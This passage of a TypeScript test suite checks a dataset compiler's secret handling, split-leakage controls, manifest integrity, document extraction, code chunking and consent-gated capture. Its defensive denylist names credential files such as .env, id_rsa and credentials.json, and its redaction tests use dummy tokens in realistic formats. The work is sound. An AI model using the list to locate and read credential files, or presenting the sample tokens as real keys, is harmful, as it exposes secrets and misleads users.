      for (const denied of ['.env', '.env.production', 'a/.ENV.local', 'id_rsa', 'keys/id_ed25519.pub', 'x/credentials.json', 'service-account-prod.json', 'main.tfvars', '.npmrc', '.pypirc', '.netrc', 'cert.pem', 'tls.key', 'store.p12', 'store.pfx', 'node_modules/a.js', 'a/.git/config', '.agent-os/forge/x']) {
        assert.equal(isForgeDeniedPath(denied), true, `denylist must cover ${denied}`);
      }
      assert.equal(isForgeDeniedPath('src/environment.ts'), false);
    });

    await check('Forge redaction removes secrets surviving protocol-core (JSON/YAML/code assignments, URL creds, AIza, JWT, key bodies, mid-line KEY=value) without mangling ordinary code', () => {
      const secrets: Array<[string, string]> = [
        ['{\n  "password": "hunter2hunter2hunter2"\n}', 'hunter2hunter2hunter2'],
        ['const DB_PASSWORD = "correcthorsebatterystaple";', 'correcthorsebatterystaple'],
        ["api_key: abcdef123456XYZ\n", 'abcdef123456XYZ'],
        ['password: correcthorsebattery', 'correcthorsebattery'],
        ['url = "postgres://admin:S3cretPass@db:5432/x"', 'S3cretPass'],
        ['cfg = { "k": "AIzaSyD-abcdefghijklmnopqrstuvwxyz12345" }', 'AIzaSyD-abcdefghijklmnopqrstuvwxyz12345'],
        ['auth eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U', 'dozjgNryP4J3jVmNHl0w5N'],
        ['MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQ', 'MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQ'],
        ['see DB_PASSWORD=hunter2hunter2 here', 'hunter2hunter2'],
        ['git clone https://ghp_abcdefghijklmnopqrstuvwxyz0123456789@github.com/x/y', 'ghp_abcdefghijklmnopqrstuvwxyz0123456789'],
        ["'clientSecret': 'abcd-efgh-ijkl'", 'abcd-efgh-ijkl'],
      ];
      for (const [text, secret] of secrets) {
        const res = forgeRedactText(text);
        assert.equal(res.text.includes(secret), false, `secret survived: ${text}`);
        assert.equal(res.redacted, true);
      }
      for (const benign of ['token: string;', 'const token = getToken();', 'apiKey?: string;', 'this.token = opts.token', 'trainer = SFTTrainer(processing_class=tokenizer)', 'max_tokens=4096', 'function checkPassword(password: string) {}']) {
        assert.equal(forgeRedactText(benign).text, benign, `benign code mangled: ${benign}`);
      }
      assert.deepEqual(detectForgeSecrets('nothing here'), []);
    });

    await check('Redaction applies to every dataset text field (content, titles, sourceIds, DPO chosen/rejected, GRPO assertions) and is recorded in lineage', () => {
      const ws = join(scratch, 'ws-redact');
      mkdirSync(join(ws, 'src'), { recursive: true });
      writeFileSync(join(ws, 'src', 'app.ts'), 'const DB_PASSWORD = "correcthorsebatterystaple";\nconst cfg = { "apiKey": "AIzaSyD-abcdefghijklmnopqrstuvwxyz12345" };\nexport const url = "postgres://admin:S3cretPass@db:5432/x";\n');
      writeFileSync(join(ws, 'config.yaml'), 'database:\n  password: yamlSecretValue99\n');
      const compiled = compileForgeDataset({
        workspaceDir: ws,
        datasetId: 'ds_red',
        formats: ['sft', 'dpo', 'grpo'],
        includeRepoFiles: true,
        documents: [{ sourceId: 'kb/sk-abcdefghijklmnopqrstuvwxyz1234', sourceType: 'kb', title: 'token=ghp_abcdefghijklmnopqrstuvwxyz0123456789', content: 'Body with "secret": "inlineSecretValue"' }],
        diffPairs: [{ sourceId: 'fix1', prompt: 'Fix', chosen: 'TOKEN=chosenSecret123456', rejected: 'export PASSWORD=rejectedSecret123456' }],
        grpoItems: [{ sourceId: 'g1', prompt: 'Write test', verifierId: 'unit-test-exit-zero', expectedAssertions: ['API_KEY=assertionSecret12345'] }],
      });
      const raw = readdirSync(compiled.outputDir).map((f) => readFileSync(join(compiled.outputDir, f), 'utf8')).join('\n');
      for (const leak of ['correcthorsebatterystaple', 'AIzaSyD-abc', 'S3cretPass', 'yamlSecretValue99', 'sk-abcdefghijklmnopqrstuvwxyz1234', 'ghp_abcdefghijklmnopqrstuvwxyz0123456789', 'inlineSecretValue', 'chosenSecret123456', 'rejectedSecret123456', 'assertionSecret12345']) {
        assert.equal(raw.includes(leak), false, `leaked ${leak} (rows or manifest)`);
      }
      assert.ok(compiled.manifest.redactedCategories.length > 0);
      assert.ok(compiled.manifest.lineage.filter((r) => r.transformations.includes('redact-secrets')).length >= 4);
    });

    await check('Splits are isolated in separate files; dedup within a split and near-duplicate cross-split leakage use normalized content (not titles/paths); per-split hashes recorded; throw mode fails closed', () => {
      const ws = join(scratch, 'ws-split');
      mkdirSync(ws, { recursive: true });
      const compiled = compileForgeDataset({
        workspaceDir: ws,
        datasetId: 'ds_split',
        formats: ['sft', 'dpo', 'grpo'],
        documents: [
          { sourceId: 'eval/1', sourceType: 'kb', title: 'heldout title', content: 'EVAL ANSWER 42', split: 'held_out' },
          { sourceId: 'kb/copy', sourceType: 'kb', title: 'totally different title', content: '  eval   answer\n42 ', split: 'train' },
          { sourceId: 'kb/v', sourceType: 'kb', title: 'v', content: 'Validation Only Text', split: 'validation' },
          { sourceId: 'kb/v2', sourceType: 'kb', title: 'v2', content: 'validation only   text', split: 'train' },
          { sourceId: 'kb/a', sourceType: 'kb', title: 'Title A', content: 'Same body', split: 'train' },
          { sourceId: 'kb/b', sourceType: 'kb', title: 'Title B', content: 'same  BODY', split: 'train' },
          { sourceId: 'kb/t', sourceType: 'kb', title: 't', content: 'Train only content', split: 'train' },
        ],
        diffPairs: [{ sourceId: 'd1', prompt: 'Fix bug', chosen: 'return true;', rejected: 'return false;', split: 'train' }],
        grpoItems: [{ sourceId: 'grpo1', prompt: 'Write passing test', verifierId: 'unit-test-exit-zero', expectedAssertions: ['exit 0'], split: 'validation' }],
      });
      for (const f of ['sft', 'dpo', 'grpo'] as const) {
        for (const s of ['train', 'validation', 'held_out'] as const) {
          assert.ok(existsSync(join(compiled.outputDir, `${f}.${s}.jsonl`)), `missing ${f}.${s}.jsonl`);
        }
      }
      const train = readFileSync(join(compiled.outputDir, 'sft.train.jsonl'), 'utf8');
      const held = readFileSync(join(compiled.outputDir, 'sft.held_out.jsonl'), 'utf8');
      assert.equal(held.includes('EVAL ANSWER 42'), true);
      assert.equal(train.toLowerCase().includes('eval'), false, 'near-duplicate of held-out content leaked into train');
      assert.equal(train.toLowerCase().includes('validation only'), false, 'near-duplicate of validation content leaked into train');
      assert.equal(compiled.manifest.leakage?.droppedCount, 2);
      assert.equal(compiled.manifest.deduplicatedCount, 1, 'same body with different titles must dedup within the split');
      const sh = compiled.manifest.splitHashes!;
      assert.ok(sh.held_out.length >= 1 && sh.train.length >= 2);
      assert.equal(sh.train.some((h) => sh.held_out.includes(h)), false);
      assert.ok(compiled.manifest.lineage.every((r) => typeof r.normalizedSha256 === 'string' && r.normalizedSha256.length === 64));
      const heldOnly = loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'ds_split', manifestDigest: compiled.manifest.manifestDigest, split: 'held_out' });
      assert.ok(heldOnly.rows.length >= 1 && heldOnly.rows.every((r) => r.split === 'held_out'));

      expectForgeError(
        () =>
          compileForgeDataset({
            workspaceDir: ws,
            datasetId: 'ds_split_throw',
            formats: ['sft'],
            onSplitLeakage: 'throw',
            documents: [
              { sourceId: 'e', sourceType: 'kb', title: 'x', content: 'EVAL ANSWER 42', split: 'held_out' },
              { sourceId: 'c', sourceType: 'kb', title: 'y', content: 'eval answer 42', split: 'train' },
            ],
          }),
        FORGE_SPLIT_LEAKAGE_CODE,
      );
      expectForgeError(
        () => compileForgeDataset({ workspaceDir: ws, formats: ['grpo'], grpoItems: [{ sourceId: 'bad', prompt: 'x', verifierId: 'untrusted-exec', expectedAssertions: [] }] }),
        FORGE_UNKNOWN_VERIFIER_CODE,
      );
    });

    await check('loadVerifiedForgeDataset recomputes the digest, re-checks file + row hashes, excludes expired / purpose-ineligible / source-ineligible rows, and refuses legacy manifests', () => {
      const ws = join(scratch, 'ws-load');
      mkdirSync(ws, { recursive: true });
      const nowMs = Date.now();
      const compiled = compileForgeDataset({
        workspaceDir: ws,
        datasetId: 'ds_load',
        formats: ['sft'],
        documents: [
          { sourceId: 'src/a.md', sourceType: 'doc', title: 'a', content: 'alpha row', split: 'train' },
          { sourceId: 'other/b.md', sourceType: 'doc', title: 'b', content: 'beta row', split: 'train' },
          { sourceId: 'src/c.md', sourceType: 'doc', title: 'c', content: 'gamma row', split: 'train', expiresAt: new Date(nowMs + 60_000).toISOString() },
        ],
      });
      const digest = compiled.manifest.manifestDigest;
      assert.equal(computeDatasetManifestDigest(compiled.manifest), digest);
      assert.equal(loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'ds_load', manifestDigest: digest, split: 'train' }).rows.length, 3);
      const later = loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'ds_load', manifestDigest: digest, split: 'train', nowMs: nowMs + 120_000 });
      assert.equal(later.rows.length, 2);
      assert.equal(later.excluded.expired, 1);
      const elig = loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'ds_load', manifestDigest: digest, split: 'train', eligibleSources: ['src'] });
      assert.equal(elig.rows.length, 2);
      assert.equal(elig.excluded.ineligible, 1);
      const purpose = loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'ds_load', manifestDigest: digest, split: 'train', purpose: 'provider-reuse' });
      assert.equal(purpose.rows.length, 0);
      assert.equal(purpose.excluded.purpose, 3);
      expectForgeError(() => loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'ds_load', manifestDigest: DIGEST_A, split: 'train' }), FORGE_MANIFEST_DIGEST_MISMATCH_CODE);

      // Tamper with a row file -> integrity failure.
      const trainPath = compiled.splitFiles.sft!.train;
      const original = readFileSync(trainPath, 'utf8');
      writeFileSync(trainPath, original.replace('alpha row', 'ALPHA ROW'));
      expectForgeError(() => loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'ds_load', manifestDigest: digest, split: 'train' }), FORGE_DATASET_INTEGRITY_CODE);
      writeFileSync(trainPath, original);
      // Tamper with the manifest (widen permittedUses, keep stored digest) -> digest mismatch.
      const m = JSON.parse(readFileSync(compiled.manifestPath, 'utf8')) as ForgeDatasetManifest;
      m.lineage[0]!.permittedUses = ['local-training', 'notebook-export', 'provider-reuse'];
      writeFileSync(compiled.manifestPath, JSON.stringify(m));
      expectForgeError(() => loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'ds_load', manifestDigest: digest, split: 'train' }), FORGE_MANIFEST_DIGEST_MISMATCH_CODE);
      // Legacy manifest refused.
      writeFileSync(compiled.manifestPath, JSON.stringify({ ...m, schemaVersion: '1.0', files: undefined }));
      expectForgeError(() => loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'ds_load', manifestDigest: digest, split: 'train' }), FORGE_DATASET_UNVERIFIABLE_CODE);
      // Invalid expiry inputs throw before writing.
      expectForgeError(() => compileForgeDataset({ workspaceDir: ws, datasetId: 'ds_bad_exp', formats: ['sft'], retentionMs: Number.NaN }), FORGE_INVALID_RETENTION_CODE);
      expectForgeError(
        () => compileForgeDataset({ workspaceDir: ws, datasetId: 'ds_bad_exp', formats: ['sft'], documents: [{ sourceId: 'x', sourceType: 'doc', title: 't', content: 'c', expiresAt: 'never' }] }),
        FORGE_INVALID_RETENTION_CODE,
      );
      assert.equal(existsSync(join(ws, '.agent-os', 'forge', 'datasets', 'ds_bad_exp')), false);
    });

    // -----------------------------------------------------------------------
    // Source extractors: git history, HTML, PDF, symbol chunks
    // -----------------------------------------------------------------------
    await check('Git history ingestion: commit messages + per-file diffs via execFile, denylist/forgeignore on paths, redaction of messages and diffs', () => {
      const ws = join(scratch, 'ws-git');
      mkdirSync(join(ws, 'src'), { recursive: true });
      const git = (...args: string[]) =>
        execFileSync('git', ['-c', 'user.name=forge-test', '-c', 'user.email=forge-test@example.invalid', '-c', 'commit.gpgsign=false', '-c', 'init.defaultBranch=main', ...args], {
          cwd: ws,
          encoding: 'utf8',
          stdio: ['ignore', 'pipe', 'pipe'],
        });
      git('init', '-q');
      writeFileSync(join(ws, 'src', 'math.ts'), 'export function add(a: number, b: number) {\n  return a + b;\n}\n');
      git('add', '.');
      git('commit', '-q', '-m', 'feat: add math helper');
      writeFileSync(join(ws, 'src', 'math.ts'), 'export function add(a: number, b: number) {\n  return a + b + 0;\n}\nconst DB_PASSWORD = "diffSecretValue123";\n');
      writeFileSync(join(ws, '.env'), 'GIT_ENV_LEAK=1\n');
      writeFileSync(join(ws, '.agent-os-forgeignore'), 'ignored-dir/\n');
      mkdirSync(join(ws, 'ignored-dir'), { recursive: true });
      writeFileSync(join(ws, 'ignored-dir', 'x.ts'), 'IGNORED_DIFF_LEAK\n');
      git('add', '-f', '.');
      git('commit', '-q', '-m', 'fix: rotate key sk-abcdefghijklmnopqrstuvwxyz123456\n\nBody line');
      const compiled = compileForgeDataset({ workspaceDir: ws, datasetId: 'ds_git', formats: ['sft'], includeGitHistory: { maxCommits: 10 } });
      const gitRows = compiled.manifest.lineage.filter((r) => r.sourceType === 'git-diff');
      assert.equal(gitRows.filter((r) => r.sourceId === 'src/math.ts').length, 2, `expected 2 src/math.ts rows: ${gitRows.map((r) => r.sourceId).join(',')}`);
      assert.ok(gitRows.every((r) => /^[0-9a-f]{40}$/.test(r.sourceRevision)));
      assert.equal(gitRows.some((r) => r.sourceId === '.env' || r.sourceId.startsWith('ignored-dir/')), false);
      const all = Object.values(compiled.splitFiles.sft!).map((p) => readFileSync(p, 'utf8')).join('\n');
      assert.equal(all.includes('GIT_ENV_LEAK'), false);
      assert.equal(all.includes('IGNORED_DIFF_LEAK'), false);
      assert.equal(all.includes('sk-abcdefghijklmnopqrstuvwxyz123456'), false);
      assert.equal(all.includes('diffSecretValue123'), false);
      assert.equal(all.includes('feat: add math helper'), true);
      assert.equal(all.includes('return a + b + 0'), true);
      // Non-repo workspace: recorded, never throws.
      const plain = join(scratch, 'ws-nogit');
      mkdirSync(plain, { recursive: true });
      const res = compileForgeDataset({ workspaceDir: plain, datasetId: 'ds_nogit', formats: ['sft'], includeGitHistory: { maxCommits: 5 } });
      assert.ok((res.manifest.skipped ?? []).some((s) => s.sourceId === 'git-history'));
    });

    await check('HTML → text drops script/style/head, keeps headings/paragraphs and decodes entities; PDF extraction inflates Flate streams (Tj/TJ/hex) and skips unreadable PDFs with a reason', () => {
      const text = htmlToText('<html><head><title>T</title><style>.a{}</style></head><body><h2>Rules &amp; Notes</h2><script>alert("SCRIPT_LEAK")</script><p>First&nbsp;para &#x41;&#66;&lt;</p><ul><li>one</li><li>two</li></ul></body></html>');
      assert.equal(text.includes('SCRIPT_LEAK'), false);
      assert.equal(text.includes('.a{}'), false);
      assert.ok(text.includes('## Rules & Notes'));
      assert.ok(text.includes('First para AB<'));
      assert.ok(text.includes('- one\n- two'));
      const pdf = makePdf('BT /F1 12 Tf 72 720 Td (Hello Forge PDF \\(v1\\)) Tj 0 -14 Td [(Split) -300 (Words)] TJ T* <4865782053747220> Tj ET');
      const ex = extractPdfText(pdf);
      assert.ok(ex.text.includes('Hello Forge PDF (v1)'), ex.text);
      assert.ok(ex.text.includes('Split Words'));
      assert.ok(ex.text.includes('Hex Str'));
      assert.equal(extractPdfText(Buffer.from('%PDF-1.4\n1 0 obj\n<< /Length 5 /Filter /FlateDecode >>\nstream\nxxxxx\nendstream\nendobj\n')).text, '');
      assert.equal(extractPdfText(Buffer.from('not a pdf')).reason, 'not_a_pdf');

      const ws = join(scratch, 'ws-docs');
      mkdirSync(join(ws, 'docs'), { recursive: true });
      writeFileSync(join(ws, 'docs', 'guide.html'), '<h1>Guide Heading</h1><script>HTML_SCRIPT_LEAK()</script><p>Guide body</p>');
      writeFileSync(join(ws, 'docs', 'spec.pdf'), pdf);
      writeFileSync(join(ws, 'docs', 'broken.pdf'), Buffer.from('%PDF-1.4\ngarbage only\n'));
      const compiled = compileForgeDataset({
        workspaceDir: ws,
        datasetId: 'ds_docs',
        formats: ['sft'],
        includeRepoFiles: true,
        documents: [
          { sourceId: 'inline/legal.html', sourceType: 'doc', title: 'Legal', content: '<p>Clause &sect; 4</p><style>x{}</style>', mediaType: 'html' },
          { sourceId: 'inline/spec.pdf', sourceType: 'doc', title: 'Spec', content: '', mediaType: 'pdf', contentBase64: pdf.toString('base64') },
          { sourceId: 'inline/bad.pdf', sourceType: 'doc', title: 'Bad', content: '', mediaType: 'pdf', contentBase64: Buffer.from('nope').toString('base64') },
        ],
      });
      const all = Object.values(compiled.splitFiles.sft!).map((p) => readFileSync(p, 'utf8')).join('\n');
      assert.ok(all.includes('# Guide Heading') && all.includes('Guide body'));
      assert.equal(all.includes('HTML_SCRIPT_LEAK'), false);
      assert.ok(all.includes('Hello Forge PDF (v1)'));
      assert.ok(all.includes('Clause § 4'));
      const skipped = compiled.manifest.skipped ?? [];
      assert.ok(skipped.some((s) => s.sourceId === 'docs/broken.pdf' && s.reason.startsWith('pdf_')));
      assert.ok(skipped.some((s) => s.sourceId === 'inline/bad.pdf' && s.reason.startsWith('pdf_')));
      assert.ok(compiled.manifest.lineage.some((r) => r.transformations.includes('pdf-text-extract')));
      assert.ok(compiled.manifest.lineage.some((r) => r.transformations.includes('html-to-text')));
    });

    await check('Source code is chunked at symbol level (TS/JS/Python/Go/Rust incl. class methods) with import neighborhoods instead of whole-file blobs, with a hard chunk cap', () => {
      const tsSrc = [
        "import { helper } from './helper.js';",
        'const re = /{[a-z]+}/g;',
        '/** Adds. */',
        'export function add(a: number, b: number): number {',
        '  const s = `${a} + {${b}}`;',
        '  return a + b;',
        '}',
        'export const mul = (a: number, b: number) => {',
        '  return a * b; // }',
        '};',
        'export class Calc {',
        '  private total = 0;',
        '  constructor(seed: number) {',
        `    this.total = seed; // ${'padding '.repeat(20)}`,
        '  }',
        '  addAll(xs: number[]): number {',
        `    for (const x of xs) { this.total += x; } // ${'padding '.repeat(20)}`,
        '    return this.total;',
        '  }',
        '}',
      ].join('\n');
      const tsChunks = chunkSourceCode(tsSrc, 'typescript', { maxChunkChars: 300 });
      const names = tsChunks.map((c) => c.symbol);
      for (const n of ['add', 'mul', 'Calc.constructor', 'Calc.addAll']) assert.ok(names.includes(n), `missing TS chunk ${n}: ${names.join(',')}`);
      assert.ok(tsChunks.every((c) => c.text.length <= 300));
      const py = 'import os\n\n@decorator\ndef top(a):\n    """doc\ndef fake():\n    """\n    return a\n\nclass Box:\n    def __init__(self):\n        self.x = 1\n\n    def get(self):\n        return self.x\n';
      const pyNames = chunkSourceCode(py, 'python').map((c) => c.symbol);
      assert.deepEqual(pyNames, ['top', 'Box']);
      assert.equal(chunkSourceCode(py, 'python', { maxChunkChars: 200 }).some((c) => c.symbol === 'fake'), false);
      const bigPy = `class Big:\n${Array.from({ length: 6 }, (_, i) => `    def m${i}(self):\n        return ${i}  # ${'pad '.repeat(15)}\n`).join('\n')}`;
      assert.ok(chunkSourceCode(bigPy, 'python', { maxChunkChars: 200 }).some((c) => c.symbol === 'Big.m3' && c.kind === 'method'));
      const goNames = chunkSourceCode('package main\n\ntype Server struct {\n  port int\n}\n\nfunc (s *Server) Start() error {\n  fmt.Println("{")\n  return nil\n}\n\nfunc main() {\n}\n', 'go').map((c) => c.symbol);
      assert.deepEqual(goNames, ['Server', 'Server.Start', 'main']);
      const rsNames = chunkSourceCode("pub struct P { x: i32 }\n\nimpl P {\n    pub fn new() -> Self { P { x: 0 } }\n    fn norm<'a>(&'a self) -> i32 { let c = '{'; self.x }\n}\n\nfn main() {\n    let s = r#\"{\"#;\n}\n", 'rust').map((c) => c.symbol);
      assert.deepEqual(rsNames, ['P', 'P', 'main']);

      const ws = join(scratch, 'ws-chunks');
      mkdirSync(join(ws, 'src'), { recursive: true });
      writeFileSync(join(ws, 'src', 'helper.ts'), 'export function helper(): number {\n  return 1;\n}\n');
      writeFileSync(join(ws, 'src', 'main.ts'), "import { helper } from './helper.js';\nexport function run(): number {\n  return helper();\n}\nexport function stop(): void {\n  return;\n}\n");
      const compiled = compileForgeDataset({ workspaceDir: ws, datasetId: 'ds_chunks', formats: ['sft'], includeRepoFiles: true });
      const chunkRows = compiled.manifest.lineage.filter((r) => r.sourceType === 'repo-chunk');
      assert.deepEqual(chunkRows.map((r) => r.symbol).sort(), ['helper', 'run', 'stop']);
      const all = Object.values(compiled.splitFiles.sft!).map((p) => readFileSync(p, 'utf8')).join('\n');
      assert.ok(all.includes('Import neighborhood: src/helper.ts'), 'main.ts chunks must list their import neighborhood');
      assert.ok(all.includes('Used by: src/main.ts'), 'helper.ts chunks must list reverse neighbors');
    });

    // -----------------------------------------------------------------------
    // Background capture
    // -----------------------------------------------------------------------
    await check('Capture: default OFF, persisted per workspace (CLI/panel agree, normalized keys), requires an active background-capture grant, purges on disable/revoke, enforces kinds/pairing/held-out/provider gates, never throws', () => {
      const ws = join(scratch, 'ws-cap');
      mkdirSync(ws, { recursive: true });
      const perms = new ForgePermissionStore();
      const q = new ForgeBackgroundCaptureQueue({ maxQueueSize: 3, permissionStore: perms });
      const ev = (over: Partial<ForgeCaptureEvent> = {}): ForgeCaptureEvent => ({ sourceId: 'src/a.ts', kind: 'verified_diff', workspaceDir: ws, prompt: 'p', chosen: 'c', outcomePassed: true, ...over });

      assert.equal(q.isEnabled(ws), false);
      assert.equal(q.enqueue(ev()).reason, 'capture_disabled');
      q.setEnabled(`${ws}/`, true);
      assert.equal(existsSync(join(ws, '.agent-os', 'forge', 'capture.json')), true);
      assert.equal(readForgeCaptureState(ws).enabled, true);
      assert.equal(q.isEnabled(ws), true, 'trailing-slash variant must address the same workspace');
      const cli = new ForgeBackgroundCaptureQueue({ permissionStore: perms });
      assert.equal(cli.isEnabled(ws), true, 'a second process/queue must see the persisted toggle');

      assert.equal(q.enqueue(ev()).reason, 'capture_grant_required');
      const grant = perms.issueGrant({ workspaceDir: ws, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['src'] });
      assert.equal(q.enqueue(ev({ sourceId: 'src-private/x' })).reason, 'source_not_eligible');
      assert.equal(q.enqueue(ev({ kind: 'worktree-diff' as ForgeCaptureEventKind })).reason, 'unknown_kind');
      assert.equal(q.enqueue(ev({ outcomePassed: false })).reason, 'outcome_not_verified');
      assert.equal(q.enqueue(ev({ isHeldOutReplay: true })).reason, 'held_out_replay_excluded');
      assert.equal(q.enqueue(ev({ providerId: 'frontier-x' })).reason, 'provider_reuse_denied');
      assert.equal(q.enqueue(ev({ kind: 'retry_resolved' })).reason, 'unpaired_negative_rejected');
      assert.equal(q.enqueue(ev({ kind: 'verifier_task', verifierId: 'bogus' })).reason, 'unapproved_verifier');
      assert.equal(q.enqueue(null as unknown as ForgeCaptureEvent).accepted, false);
      assert.equal(q.enqueue(ev({ workspaceDir: join(scratch, 'does-not-exist') })).accepted, false);

      assert.equal(q.enqueue(ev({ chosen: 'c1' })).accepted, true);
      assert.equal(q.enqueue(ev({ kind: 'sandbox_undo_fixed', chosen: 'c2', rejected: 'r2' })).accepted, true);
      assert.equal(q.enqueue(ev({ kind: 'verifier_task', verifierId: 'unit-test-exit-zero', chosen: 'c3', expectedAssertions: ['exit 0'] })).accepted, true);
      assert.equal(q.enqueue(ev({ chosen: 'c4' })).reason, 'queue_full_dropped');
      assert.equal(q.getStats(ws).droppedCount, 1);

      // Disabling from another process purges queued events on next access.
      cli.setEnabled(ws, false);
      assert.equal(q.isEnabled(ws), false);
      assert.equal(q.getStats(ws).queuedCount, 0);
      assert.equal(q.flushToDataset(ws), null);

      // Revoking the capture grant purges queued events.
      q.setEnabled(ws, true);
      assert.equal(q.enqueue(ev({ chosen: 'c5' })).accepted, true);
      perms.revokeGrant(grant.grantId, 'owner_revoked');
      assert.equal(q.getStats(ws).queuedCount, 0);
      assert.ok(q.getStats(ws).purgedCount >= 4);
      assert.equal(q.enqueue(ev({ chosen: 'c6' })).accepted, false);
    });

    await check('Capture flush: rows labeled background-capture only, retention expiresAt on queue and rows with on-disk purge, byte cap, held-out exclusion, splice-on-success only, enabled flag honored', () => {
      const ws = join(scratch, 'ws-cap-flush');
      mkdirSync(ws, { recursive: true });
      const perms = new ForgePermissionStore();
      let now = Date.parse('2026-06-01T00:00:00Z');
      perms.issueGrant({ workspaceDir: ws, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['*'], ttlMs: 300 * 24 * 3600 * 1000, nowMs: now });
      const day = 24 * 3600 * 1000;
      const q = new ForgeBackgroundCaptureQueue({ permissionStore: perms, maxEventBytes: 1024, retentionMs: 30 * day, now: () => now });
      q.setEnabled(ws, true);
      const ev = (over: Partial<ForgeCaptureEvent> = {}): ForgeCaptureEvent => ({ sourceId: 'src/a.ts', kind: 'verified_diff', workspaceDir: ws, prompt: 'task', chosen: 'diff', outcomePassed: true, ...over });

      assert.equal(q.enqueue(ev({ chosen: 'x'.repeat(2048) })).reason, 'event_too_large');
      assert.equal(q.getStats(ws).oversizeDroppedCount, 1);

      // Secrets are NOT redacted on the hot path, but are redacted in the flushed dataset.
      assert.equal(q.enqueue(ev({ prompt: 'Fix login', chosen: 'const DB_PASSWORD = "hotPathSecret123";' })).accepted, true);
      assert.equal(q.enqueue(ev({ kind: 'retry_resolved', prompt: 'Retry', chosen: 'good()', rejected: 'bad()' })).accepted, true);
      assert.equal(q.enqueue(ev({ kind: 'memory_update', prompt: 'Diary', chosen: 'Remember the build order' })).accepted, true);

      // Splice only after success: make the dataset dir path a file so the compile fails.
      mkdirSync(join(ws, '.agent-os', 'forge', 'datasets'), { recursive: true });
      writeFileSync(join(ws, '.agent-os', 'forge', 'datasets', 'cap_fail'), 'not a dir');
      assert.throws(() => q.flushToDataset(ws, 'cap_fail'));
      assert.equal(q.getStats(ws).queuedCount, 3, 'failed flush must not lose queued events');
      expectForgeError(() => q.flushToDataset(ws, '../escape'), FORGE_INVALID_DATASET_ID_CODE);
      assert.equal(q.getStats(ws).queuedCount, 3);
      rmSync(join(ws, '.agent-os', 'forge', 'datasets', 'cap_fail'));

      const flushed = q.flushToDataset(ws, 'cap_1')!;
      assert.ok(flushed);
      assert.equal(q.getStats(ws).queuedCount, 0);
      assert.equal(flushed.manifest.origin, 'background-capture');
      assert.ok(flushed.manifest.lineage.every((r) => r.permittedUses.length === 1 && r.permittedUses[0] === 'background-capture'));
      assert.ok(flushed.manifest.lineage.every((r) => r.expiresAt === new Date(now + 30 * day).toISOString() && r.grantId));
      assert.equal(flushed.manifest.rowCounts.dpo, 1);
      const allText = readdirSync(flushed.outputDir).map((f) => readFileSync(join(flushed.outputDir, f), 'utf8')).join('\n');
      assert.equal(allText.includes('hotPathSecret123'), false);
      const asTraining = loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'cap_1', manifestDigest: flushed.manifest.manifestDigest, split: 'train', purpose: 'local-training', nowMs: now });
      assert.equal(asTraining.rows.length, 0, 'capture-only rows must not be usable for training');

      // Held-out exclusion (registered manifest hashes + registered content).
      compileForgeDataset({ workspaceDir: ws, datasetId: 'eval_set', formats: ['sft'], nowMs: now, documents: [{ sourceId: 'eval/1', sourceType: 'kb', title: 'e', content: 'EVAL ANSWER 42', split: 'held_out' }] });
      q.registerHeldOutContent(ws, ['Secret evaluation prompt\nexpected fix']);
      assert.equal(q.enqueue(ev({ kind: 'memory_update', prompt: 'copy', chosen: 'eval   answer 42' })).accepted, true);
      assert.equal(q.enqueue(ev({ prompt: 'Secret evaluation prompt', chosen: 'expected fix' })).accepted, true);
      assert.equal(q.enqueue(ev({ prompt: 'fresh', chosen: 'fresh diff' })).accepted, true);
      const second = q.flushToDataset(ws, 'cap_2')!;
      assert.equal(q.getStats(ws).heldOutExcludedCount, 2);
      assert.equal(second.manifest.lineage.length, 1);

      // Retention: queued events expire, and flushed capture rows are purged from disk on a later flush.
      assert.equal(q.enqueue(ev({ prompt: 'stale', chosen: 'stale diff' })).accepted, true);
      now += 31 * day;
      assert.equal(q.enqueue(ev({ prompt: 'new', chosen: 'new diff' })).accepted, true);
      const third = q.flushToDataset(ws, 'cap_3')!;
      assert.equal(q.getStats(ws).expiredCount, 1);
      assert.equal(third.manifest.lineage.length, 1);
      const cap1 = JSON.parse(readFileSync(flushed.manifestPath, 'utf8')) as ForgeDatasetManifest;
      assert.ok(cap1.lineage.every((r) => r.purged === true));
      assert.equal(readFileSync(join(flushed.outputDir, 'sft.train.jsonl'), 'utf8') + readFileSync(join(flushed.outputDir, 'sft.held_out.jsonl'), 'utf8') + readFileSync(join(flushed.outputDir, 'sft.validation.jsonl'), 'utf8'), '');
      const evalManifest = JSON.parse(readFileSync(join(ws, '.agent-os', 'forge', 'datasets', 'eval_set', 'lineage-manifest.json'), 'utf8')) as ForgeDatasetManifest;
      assert.ok(evalManifest.lineage.every((r) => !r.purged), 'retention purge on flush only touches background-capture datasets');

      // Enabled flag honored by flush.
      assert.equal(q.enqueue(ev({ prompt: 'later', chosen: 'later diff' })).accepted, true);
      q.setEnabled(ws, false);
      assert.equal(q.flushToDataset(ws, 'cap_4'), null);
      assert.equal(existsSync(join(ws, '.agent-os', 'forge', 'datasets', 'cap_4')), false);
    });

    await check('Capture hot path: p95 enqueue < 2 ms over 1000 realistic events (no redaction on enqueue)', () => {
      const ws = join(scratch, 'ws-cap-perf');
      mkdirSync(ws, { recursive: true });
      const perms = new ForgePermissionStore();
      perms.issueGrant({ workspaceDir: ws, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['*'] });
      const q = new ForgeBackgroundCaptureQueue({ permissionStore: perms, maxQueueSize: 2000 });
      q.setEnabled(ws, true);
      const diffLine = '+  const value = compute(1234, 5678); // token=abcdef1234567890 4111 1111 1111 1111\n';
      const samples: number[] = [];
      for (let i = 0; i < 1100; i++) {
        const size = 2000 + ((i * 7919) % 30000);
